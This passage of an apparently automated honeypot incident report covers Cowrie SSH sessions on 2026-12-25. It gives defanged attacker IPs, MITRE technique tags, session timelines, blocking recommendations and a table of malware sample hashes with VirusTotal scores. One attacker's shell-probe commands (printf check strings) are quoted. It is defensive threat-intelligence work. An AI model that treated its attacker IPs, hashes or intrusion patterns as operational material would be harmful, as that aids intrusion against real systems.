| `2026-12-25 00:07:41` | `cowrie.login.success` |
| `2026-12-25 00:07:42` | `cowrie.session.params` |
| `2026-12-25 00:07:42` | `cowrie.command.input` |
| `2026-12-25 00:07:42` | `cowrie.log.closed` |
| `2026-12-25 00:07:42` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.124.116[.]194` to AbuseIPDB if not already reported
- [ ] Block `138.124.116[.]194` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dcc6d3fbf828

| Field | Detail |
|---|---|
| **Source IP** | `2.57.122[.]150` |
| **First Seen** | 2026-12-25 00:07 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_abc73b4362875ea2e68b3ed86725efdf_small_control'"'"' '"'"'check_abc73b4362875ea2e68b3ed86725efdf'"'"'', printf '\n%s|%s\n' 'check_abc73b4362875ea2e68b3ed86725efdf_small_control' 'check_abc73b4362875ea2e68b3ed86725efdf', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_abc73b4362875ea2e68b3ed86725efdf_small_math'"'"' "$((108*307+35))"', (108*307+35, printf '\n%s|%s\n' 'check_abc73b4362875ea2e68b3ed86725efdf_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:07:53` | `cowrie.session.connect` |
| `2026-12-25 00:07:54` | `cowrie.client.version` |
| `2026-12-25 00:07:54` | `cowrie.client.kex` |
| `2026-12-25 00:07:57` | `cowrie.login.success` |
| `2026-12-25 00:07:58` | `cowrie.client.size` |
| `2026-12-25 00:07:59` | `cowrie.session.params` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| `2026-12-25 00:08:00` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `2.57.122[.]150` to AbuseIPDB if not already reported
- [ ] Block `2.57.122[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-25cd5c405e2c

| Field | Detail |
|---|---|
| **Source IP** | `201.184.50[.]251` |
| **First Seen** | 2026-12-25 00:07 |
| **Last Seen** | 2026-12-25 00:07 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:07:56` | `cowrie.session.connect` |
| `2026-12-25 00:07:56` | `cowrie.client.version` |
| `2026-12-25 00:07:56` | `cowrie.client.kex` |
| `2026-12-25 00:07:57` | `cowrie.login.success` |
| `2026-12-25 00:07:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `201.184.50[.]251` to AbuseIPDB if not already reported
- [ ] Block `201.184.50[.]251` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cdbc7ff5054f

| Field | Detail |
|---|---|
| **Source IP** | `121.40.60[.]119` |
| **First Seen** | 2026-12-25 00:08 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:08:10` | `cowrie.session.connect` |
| `2026-12-25 00:08:10` | `cowrie.client.version` |
| `2026-12-25 00:08:11` | `cowrie.client.kex` |
| `2026-12-25 00:08:12` | `cowrie.login.success` |
| `2026-12-25 00:08:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.40.60[.]119` to AbuseIPDB if not already reported
- [ ] Block `121.40.60[.]119` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-991738d97c7f

| Field | Detail |
|---|---|
| **Source IP** | `129.121.147[.]193` |
| **First Seen** | 2026-12-25 00:08 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:08:29` | `cowrie.session.connect` |
| `2026-12-25 00:08:29` | `cowrie.client.version` |
| `2026-12-25 00:08:29` | `cowrie.client.kex` |
| `2026-12-25 00:08:31` | `cowrie.login.success` |
| `2026-12-25 00:08:33` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `129.121.147[.]193` to AbuseIPDB if not already reported
- [ ] Block `129.121.147[.]193` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-07ab5991b116

| Field | Detail |
|---|---|
| **Source IP** | `167.172.20[.]50` |
| **First Seen** | 2026-12-25 00:08 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:08:44` | `cowrie.session.connect` |
| `2026-12-25 00:08:44` | `cowrie.client.version` |
| `2026-12-25 00:08:44` | `cowrie.client.kex` |
| `2026-12-25 00:08:44` | `cowrie.login.success` |
| `2026-12-25 00:08:44` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `167.172.20[.]50` to AbuseIPDB if not already reported
- [ ] Block `167.172.20[.]50` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-11fd7ae6fffb

| Field | Detail |
|---|---|
| **Source IP** | `67.205.177[.]222` |
| **First Seen** | 2026-12-25 00:08 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:08:47` | `cowrie.session.connect` |
| `2026-12-25 00:08:47` | `cowrie.client.version` |
| `2026-12-25 00:08:47` | `cowrie.client.kex` |
| `2026-12-25 00:08:47` | `cowrie.login.success` |
| `2026-12-25 00:08:47` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `67.205.177[.]222` to AbuseIPDB if not already reported
- [ ] Block `67.205.177[.]222` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dd419745bb89

| Field | Detail |
|---|---|
| **Source IP** | `5.202.196[.]191` |
| **First Seen** | 2026-12-25 00:08 |
| **Last Seen** | 2026-12-25 00:08 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:08:54` | `cowrie.session.connect` |
| `2026-12-25 00:08:54` | `cowrie.client.version` |
| `2026-12-25 00:08:54` | `cowrie.client.kex` |
| `2026-12-25 00:08:55` | `cowrie.login.success` |
| `2026-12-25 00:08:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `5.202.196[.]191` to AbuseIPDB if not already reported
- [ ] Block `5.202.196[.]191` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7b529090ef10

| Field | Detail |
|---|---|
| **Source IP** | `118.97.196[.]34` |
| **First Seen** | 2026-12-25 00:09 |
| **Last Seen** | 2026-12-25 00:09 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-25 00:09:03` | `cowrie.session.connect` |
| `2026-12-25 00:09:03` | `cowrie.client.version` |
| `2026-12-25 00:09:03` | `cowrie.client.kex` |
| `2026-12-25 00:09:04` | `cowrie.login.success` |
| `2026-12-25 00:09:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `118.97.196[.]34` to AbuseIPDB if not already reported
- [ ] Block `118.97.196[.]34` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (84) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-9f5a7ebc663c | HIGH | `34.29.47[.]15` | 2026-12-25 00:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-66360133ffef | HIGH | `101.96.195[.]17` | 2026-12-25 00:09 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9b635884aaca | HIGH | `2.57.122[.]150` | 2026-12-25 00:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c4bdb37ac7ee | HIGH | `172.190.220[.]228` | 2026-12-25 00:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d8b529bb09a1 | HIGH | `159.223.37[.]230` | 2026-12-25 00:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ffd472f57c50 | HIGH | `160.251.105[.]208` | 2026-12-25 00:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6c6f4bf3a8dc | HIGH | `2.57.122[.]150` | 2026-12-25 00:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f9d3ab028b11 | HIGH | `107.170.76[.]103` | 2026-12-25 00:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4fce51a75eb1 | HIGH | `4.157.250[.]195` | 2026-12-25 00:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6b03fe16227e | HIGH | `168.232.150[.]231` | 2026-12-25 00:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5ea144b21dda | HIGH | `185.113.10[.]104` | 2026-12-25 00:11 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cf051da1606f | HIGH | `2.57.122[.]150` | 2026-12-25 00:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c1fb58876156 | HIGH | `149.71.241[.]51` | 2026-12-25 00:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4d8bf119b440 | HIGH | `172.191.94[.]172` | 2026-12-25 00:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a9028875f7a9 | HIGH | `172.190.216[.]105` | 2026-12-25 00:13 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d9d1dbc3639e | HIGH | `2.57.122[.]150` | 2026-12-25 00:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-53cc694bc706 | HIGH | `143.198.223[.]41` | 2026-12-25 00:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9e4365a84853 | HIGH | `103.112.54[.]86` | 2026-12-25 00:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-818e5a968b34 | HIGH | `8.155.32[.]221` | 2026-12-25 00:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b08903fd5c76 | HIGH | `2.57.122[.]150` | 2026-12-25 00:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-df2cbe0e54c3 | HIGH | `178.49.109[.]109` | 2026-12-25 00:15 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6f4265a1db88 | HIGH | `139.59.66[.]22` | 2026-12-25 00:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9b54efb5ddb1 | HIGH | `172.190.51[.]254` | 2026-12-25 00:16 | Y | 0 | 0 | `T1078 · T1592` |
| IR-71509fa55752 | HIGH | `2.57.122[.]150` | 2026-12-25 00:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-31e6a3bb013a | HIGH | `20.197.52[.]179` | 2026-12-25 00:17 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d95e57ceccf9 | HIGH | `2.57.122[.]150` | 2026-12-25 00:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b6d0bc9b6c79 | HIGH | `2.57.122[.]150` | 2026-12-25 00:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aafe09daab0a | HIGH | `2.57.122[.]150` | 2026-12-25 00:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d6bd8ed8c1f1 | HIGH | `2.57.122[.]150` | 2026-12-25 00:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e9d396be6045 | HIGH | `2.57.122[.]150` | 2026-12-25 00:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-372c2114b2ed | HIGH | `2.57.122[.]150` | 2026-12-25 00:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-94ecde88f336 | HIGH | `2.57.122[.]150` | 2026-12-25 00:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7acdd42e0439 | HIGH | `2.57.122[.]150` | 2026-12-25 00:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-04af58629a66 | HIGH | `139.59.92[.]30` | 2026-12-25 00:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-098ce4601153 | HIGH | `2.57.122[.]150` | 2026-12-25 00:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-414b4eac40a2 | HIGH | `2.57.122[.]150` | 2026-12-25 00:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-26ac8f6f243c | HIGH | `2.57.122[.]150` | 2026-12-25 00:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d76d1ee1f4e6 | HIGH | `2.57.122[.]150` | 2026-12-25 00:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-32482047f36e | HIGH | `171.244.39[.]95` | 2026-12-25 00:34 | Y | 0 | 0 | `T1078 · T1592` |
| IR-97344bf41d5c | HIGH | `2.57.122[.]150` | 2026-12-25 00:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-21e534d872e6 | HIGH | `2.57.122[.]150` | 2026-12-25 00:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-69dc7f12d2b5 | HIGH | `161.248.189[.]68` | 2026-12-25 00:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1fd82ce0bfaa | HIGH | `2.57.122[.]150` | 2026-12-25 00:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6bbb1f089e76 | HIGH | `82.141.237[.]225` | 2026-12-25 00:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2e1f5b62ca0a | HIGH | `2.57.122[.]150` | 2026-12-25 00:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-33aec05bb0e0 | HIGH | `14.103.71[.]220` | 2026-12-25 00:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9f2b1d995631 | HIGH | `2.57.122[.]150` | 2026-12-25 00:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-cc2a15330368 | HIGH | `2.57.122[.]150` | 2026-12-25 00:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-54bbc5c649a7 | HIGH | `8.217.107[.]166` | 2026-12-25 00:43 | Y | 0 | 0 | `T1078 · T1592` |
| IR-12b492fe4c92 | HIGH | `2.57.122[.]150` | 2026-12-25 00:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2471afa3a26a | HIGH | `47.236.30[.]98` | 2026-12-25 00:44 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2633c2fc4ffc | HIGH | `2.57.122[.]150` | 2026-12-25 00:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aad0eb873bce | HIGH | `144.22.238[.]238` | 2026-12-25 00:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-92f40a7ee23e | HIGH | `2.57.122[.]150` | 2026-12-25 00:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-59ec83037cd2 | HIGH | `47.237.170[.]65` | 2026-12-25 00:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-32d2fa7bb9e6 | HIGH | `8.219.182[.]144` | 2026-12-25 00:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2a8a9cbc4c52 | HIGH | `2.57.122[.]150` | 2026-12-25 00:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d331fccd5557 | HIGH | `2.57.122[.]150` | 2026-12-25 00:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-76ced9ce8c52 | HIGH | `20.2.89[.]114` | 2026-12-25 00:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bf0477971320 | HIGH | `2.57.122[.]150` | 2026-12-25 00:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-27c811b10c00 | HIGH | `49.51.201[.]22` | 2026-12-25 00:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-d05aa006743a | HIGH | `2.57.122[.]150` | 2026-12-25 00:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-249a541498e3 | HIGH | `2.57.122[.]150` | 2026-12-25 00:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5ecdb820a327 | HIGH | `2.57.122[.]150` | 2026-12-25 00:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f3a271579f43 | HIGH | `2.57.122[.]150` | 2026-12-25 00:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8558155bb9f1 | HIGH | `2.57.122[.]150` | 2026-12-25 00:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5abb0c78c929 | HIGH | `2.57.122[.]150` | 2026-12-25 00:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a174071771fb | HIGH | `91.99.6[.]184` | 2026-12-25 01:59 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7af83a6bcc50 | HIGH | `14.103.90[.]3` | 2026-12-25 02:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-43abfa0e6acf | HIGH | `159.89.229[.]35` | 2026-12-25 02:06 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a1c53a9253f0 | HIGH | `68.183.161[.]41` | 2026-12-25 02:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-255590507e7b | HIGH | `36.71.68[.]184` | 2026-12-25 02:08 | Y | 8 | 1 | `T1021.004 · T1078 · T1083` |
| IR-f712f22d1fba | HIGH | `36.71.68[.]184` | 2026-12-25 02:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-717d535cf620 | HIGH | `124.222.87[.]2` | 2026-12-25 02:10 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ae27d81f40fd | HIGH | `64.226.122[.]95` | 2026-12-25 02:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-dfcf7ff712a7 | HIGH | `47.237.26[.]6` | 2026-12-25 02:18 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5aa739cb4948 | HIGH | `159.223.37[.]230` | 2026-12-25 02:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bb6d43b4c73c | HIGH | `43.161.241[.]127` | 2026-12-25 02:20 | Y | 0 | 0 | `T1078 · T1592` |
| IR-518772abf51b | HIGH | `185.143.197[.]45` | 2026-12-25 02:28 | Y | 0 | 0 | `T1078 · T1592` |
| IR-5fc01fc714ae | HIGH | `77.90.185[.]29` | 2026-12-25 02:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-3a4304872ff5 | HIGH | `220.118.173[.]234` | 2026-12-25 02:37 | Y | 0 | 0 | `T1078 · T1592` |
| IR-ab3cb4a9026c | HIGH | `103.142.24[.]248` | 2026-12-25 02:38 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6cf37b4ceae8 | HIGH | `14.103.118[.]177` | 2026-12-25 02:40 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9eb7c76b611b | HIGH | `47.113.178[.]215` | 2026-12-25 02:48 | Y | 0 | 0 | `T1078 · T1592` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `139.19.117[.]129` | **2** | 2026-12-25 00:01 | 2026-12-25 02:01 | 0m | 4 | `T1110.001 · T1592` | 🟢 LOW |
| `101.96.195[.]17` | 1 | 2026-12-25 00:09 | 2026-12-25 00:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `106.75.224[.]197` | 1 | 2026-12-25 00:01 | 2026-12-25 00:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `138.68.143[.]68` | 1 | 2026-12-25 01:58 | 2026-12-25 01:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `14.103.114[.]244` | 1 | 2026-12-25 00:28 | 2026-12-25 00:30 | 120s | 0 | `T1592` | 🟢 LOW |
| `14.103.71[.]220` | 1 | 2026-12-25 00:40 | 2026-12-25 00:42 | 120s | 0 | `T1592` | 🟢 LOW |
| `184.105.139[.]68` | 1 | 2026-12-25 01:34 | 2026-12-25 01:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `185.84.188[.]116` | 1 | 2026-12-25 00:30 | 2026-12-25 00:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.195.16[.]41` | 1 | 2026-12-25 01:08 | 2026-12-25 01:10 | 120s | 0 | `T1592` | 🟢 LOW |
| `187.189.95[.]94` | 1 | 2026-12-25 01:50 | 2026-12-25 01:50 | 13s | 0 | `T1592` | 🟢 LOW |
| `189.84.223[.]59` | 1 | 2026-12-25 02:33 | 2026-12-25 02:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `209.38.208[.]230` | 1 | 2026-12-25 02:17 | 2026-12-25 02:18 | 20s | 0 | `T1592` | 🟢 LOW |
| `41.204.236[.]202` | 1 | 2026-12-25 02:26 | 2026-12-25 02:26 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.148.10[.]61` | 1 | 2026-12-25 00:34 | 2026-12-25 00:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.79.115[.]134` | 1 | 2026-12-25 01:43 | 2026-12-25 01:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]62` | 1 | 2026-12-25 02:35 | 2026-12-25 02:35 | 2s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-25 01:13 | 2026-12-25 01:14 | 72s | 0 | `T1592` | 🟢 LOW |
| `87.236.176[.]97` | 1 | 2026-12-25 01:34 | 2026-12-25 01:34 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
